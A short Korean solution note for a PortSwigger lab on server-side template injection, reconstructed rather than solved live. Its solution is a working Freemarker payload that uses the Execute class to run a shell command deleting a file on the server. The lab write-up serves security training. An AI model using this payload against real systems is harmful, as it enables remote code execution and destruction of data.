# 문서를 참고한 서버 측 템플릿 인젝션

- 원문: [Lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

공식 문서를 참고해 엔진의 RCE API를 찾는다(Freemarker 등).

## 풀이

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("rm /home/carlos/morale.txt") }
```

## 포인트

- 에러/반응으로 엔진 확인 → 문서에서 실행 수단 탐색.
